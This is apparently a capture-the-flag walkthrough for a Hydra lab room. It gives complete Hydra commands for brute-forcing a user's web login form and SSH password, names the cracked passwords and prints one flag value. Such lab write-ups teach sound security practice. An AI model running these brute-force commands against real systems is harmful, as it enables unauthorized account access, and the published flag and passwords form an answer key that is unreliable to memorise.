# Hydra Introduction
## Read the above and have Hydra at the ready.
**No answer needed**

# Using Hydra
## Use Hydra to bruteforce molly's web password. What is flag 1?
Run `hydra -t 64 -l molly -P /path/to/wordlist IP http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V` after you get the password (sunshine) use the credentials to login and get the flag.

**THM{2673a7dd116de68e85c48ec0b1f2612e}**

## Use Hydra to bruteforce molly's SSH password. What is flag 2?
Run `hydra -t 64 -l molly -P /path/to/wordlist IP ssh -V`. Use the password (butterfly) to login by running `ssh molly@IP` and get the flag by running `cat flag2.txt`.

